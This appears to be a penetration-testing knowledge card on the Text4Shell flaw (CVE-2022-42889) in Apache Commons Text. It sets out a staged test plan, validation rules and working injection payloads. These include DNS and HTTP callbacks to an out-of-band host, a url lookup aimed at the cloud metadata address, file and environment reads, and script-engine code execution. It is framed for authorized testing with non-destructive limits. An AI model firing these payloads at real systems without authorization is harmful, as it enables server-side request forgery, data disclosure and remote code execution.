# Apache Commons Text String Interpolation Injection (Text4Shell)

`pentesting-web/commons-text-string-interpolation.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/commons-text-string-interpolation.md)

> User input reaching Commons Text StringSubstitutor.createInterpolator().replace() lets an attacker pick a StringLookup prefix, enabling DNS/HTTP exfil and (via script lookup) code execution — CVE-2022-42889 Text4Shell.

## Fire when you see (fingerprints)
- Java app using Apache Commons Text StringSubstitutor / createInterpolator()
- Commons Text versions 1.5 to 1.9 (dangerous lookups default-on)
- User input reflected/processed through an interpolator .replace(...)
- ${prefix:name} style interpolation accepted in input
- Even patched 1.10.0+ if StringLookupFactory.defaultStringLookups system property re-enables lookups


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* confirm a JVM surface that reflects/processes user input through an interpolator — commons-text in a readable dependency manifest/bundle, a stack-trace frame naming `org.apache.commons.text`, or any submitted `${x}` that comes back expanded · *expect:* evidence input reaches `StringSubstitutor.createInterpolator().replace()` (literal `${x}` altered, or a JVM error referencing commons-text) · *→* pass: P1 · fail: class not present, stop.
- [P0.2] controlled account; proxy on; baseline each candidate field echoing a literal `${probe}` **unchanged** (no expansion = clean baseline to diff against).

**P1 · Surface mapping**
- [P1.1] enumerate every user input later rendered/processed server-side that could reach an interpolator `.replace()`: search fields, templated notifications/emails, filename/label fields, report/export titles, logged-then-templated headers (User-Agent). One line per sink.
- [P1.2] prioritise JVM services that format strings — file/PDF/report generators, notification/templating/rules engines — the usual `createInterpolator` homes.

**P2 · Detection probes**
- [P2.1] *trigger:* sink reaches an interpolator · *do:* inject `${dns:address|<uniq>.<oast>}` (see Payloads) into each mapped sink · *expect:* DNS lookup at OAST carrying your `<uniq>` label · *→* pass: P3 · fail: next probe. Floor: OAST callback only, benign.
- [P2.2] *do:* inject `${url:UTF-8:http://<uniq>.<oast>/}` · *expect:* inbound HTTP hit at OAST with label (url lookup + outbound fetch) · *→* pass: P3 (also flags SSRF) · fail: next.
- [P2.3] *do:* inject `${script:javascript:3 + 4}` · *expect:* literal `7` reflected where the field renders (script engine live) · *→* pass: P3 · fail: script off / no Nashorn → try P2.4.
- [P2.4] *do:* inject default-on `${env:PATH}` / `${file:UTF-8:/etc/hostname}` · *expect:* PATH value or hostname reflected (discloses even on "patched" 1.10.0+ builds) · *→* pass: P3 · fail: no expansion on any lookup anywhere → class refuted here.

**P3 · Confirmation**
- [P3.1] *do:* deterministic DNS confirm — send `${dns:address|a.<oast>}` then `${dns:address|b.<oast>}`, plus a literal-`${x}` control · *expect:* two distinct label-matched callbacks 1:1 to the payloads, zero callback for the control · *→* pass: P4.
- [P3.2] *trigger:* P2.3 fired · *do:* vary arithmetic `3+4`→`6*7` · *expect:* output tracks `7`→`42` (evaluation, not reflection) · *→* pass: P4.

**P4 · Exploitation ladder**
- [P4.1] *do:* read one local value via `${file:UTF-8:/etc/hostname}` / `${env:PATH}` · *expect:* single hostname/PATH returned · floor: one-record disclosure proof, stop. · *→* pass: P4.2.
- [P4.2] *trigger:* P2.2 url lookup confirmed · *do:* point url lookup at an internal-only address (e.g. `${url:UTF-8:http://169.254.169.254/latest/meta-data/}` or an internal host) · *expect:* internal body/metadata returned, or distinct timing/error vs an external control · floor: ONE benign GET, no writes. · *→* pass: P4.3.
- [P4.3] *trigger:* P2.3/P3.2 proved script eval · *do:* (operator-fires) one benign read-only command — `${script:javascript:java.lang.System.getProperty("user.name")}` · *expect:* username reflected = code execution (Text4Shell RCE) · floor: single non-destructive read; NO file writes, shell-spawning, or persistence. · *→* pass: P5.

**P5 · Escalation & chaining**
- [P5.1] url lookup → full SSRF (Related: SSRF): reach one internal service, return one benign proof, then stop; chain file/env/sys reads to map config + environment.
- [P5.2] script lookup → full RCE only with explicit operator approval; otherwise cap demonstrated ceiling at single-command exec. Honesty: Nashorn removed in JDK 15 — if script is dead but dns/url fire, ceiling = SSRF/infoleak, report that, not imagined RCE. Same `${prefix:name}` mechanic as Log4Shell (distinct lib) and sibling to SSTI / Java EL injection (Related) — probe those sinks if the same input reaches them.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture: baseline literal-echo req, modified-payload req, the changed variable (label a vs b; `3+4` vs `6*7`), timestamped OAST callback logs, disclosure/exec output, raw req/resp, HAR. Run the 8-gate. Severity = demonstrated ceiling: RCE only if script exec landed, else SSRF or infoleak.

**P7 · Write-back**
- record confirmed / refuted (e.g. "dns+url fired, script dead — JDK17 no Nashorn, ceiling SSRF") / blocked-by-control + evidence ref to this card's `## Live results` and engagement memory (refutations are first-class).


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a unique-token OOB callback from `${dns:address|<uniq>.<oast>}` / `${url:UTF-8:http://<uniq>.<oast>/}`, OR a benign evaluation marker from `${script:javascript:3 + 4}`→`7` that tracks when varied (`6*7`→`42`, evaluation not reflection) — each appearing only with the payload, not with a literal-`${probe}` control. The DNS confirm sends two distinct labels (`a.<oast>`, `b.<oast>`) matching 1:1 the payloads, zero callback for the control.
- **Success shapes:** `dns` lookup (DNS callback) · `url` lookup (HTTP callback + SSRF) · `script` lookup (arithmetic / `System.getProperty` eval = Text4Shell RCE) · default-on `env`/`sys`/`file` disclosure (`${env:PATH}`, `${file:UTF-8:/etc/hostname}`), which still fire on "patched" 1.10.0+ builds when the `defaultStringLookups` system property re-enables them. Nashorn removed in JDK 15 → `script` may be dead while `dns`/`url` still fire; a silent `script` is not a negative for the other lookups.
- **Benign proof (floor):** one OAST callback carrying the unique label, or one evaluated arithmetic marker, or one non-secret local value (`/etc/hostname`, `PATH`); for the `url` lookup, one benign internal GET. Stop at proof — no file writes, no shell-spawn, no persistence; script-lookup exec only on operator fire.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: Critical — `script` lookup evaluated attacker code (RCE on the JVM). Honest fallback when `script` is dead: High/Medium for `url`-lookup SSRF reaching an internal service, Medium/Low for `env`/`file` info-disclosure. Report what the lookup actually did, never imagined RCE.
- **Fallback:** clean deterministic oracle (labelled OOB callback + arithmetic-eval marker).

**Dedup:** per-input · key = each user input reaching `StringSubstitutor.createInterpolator().replace()` (host + route-template + the field) is its own finding (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Send ${dns:address|UNIQ.oast-domain} and watch for a DNS hit carrying your label
- Send ${url:UTF-8:http://UNIQ.oast-domain/} and watch for an HTTP hit
- Send ${script:javascript:3 + 4} and look for 7 reflected back (proves script evaluation)
- A DNS or HTTP callback with your label proves the lookup ran


## Exploitation
- Choose a dangerous lookup prefix: script (ScriptEngineName:Script), url (CharsetName:URL), or dns (address|host)
- Script lookup via Nashorn javascript engine → expression / code execution
- url lookup → SSRF / outbound HTTP; dns lookup → DNS exfil oracle
- Default-on lookups env/sys/file still disclose data: ${env:PATH}, ${file:UTF-8:/etc/hostname}


## Escalation
- script lookup escalates from data disclosure to code execution (full Text4Shell RCE)
- url lookup → SSRF reaching internal services
- Chain file/env/sys lookups to read config, environment, and local files


## Bypasses
- Patched version (1.10.0+) is NOT proof lookups are off — defaultStringLookups system property can re-enable them


## Payloads
```
${dns:address|<uniq>.<oast-domain>}
${url:UTF-8:http://<uniq>.<oast-domain>/}
${script:javascript:3 + 4}
${env:PATH}
${file:UTF-8:/etc/hostname}
```


## Tools
- OAST/Burp Collaborator or interactsh (DNS/HTTP callback)


## Notes
- Nashorn (javascript engine) was removed in JDK 15 (JEP 372), so script lookup needs another script engine on newer JDKs even when dns/url still work
- Same ${prefix:name} expansion mechanic as Log4Shell but a distinct library
- 1.5-1.9 enabled script/url/dns by default (CVE-2022-42889); 1.10.0 disabled them


## Related
- Log4Shell / Log4j JNDI injection
- SSTI
- SSRF
- Java expression language injection
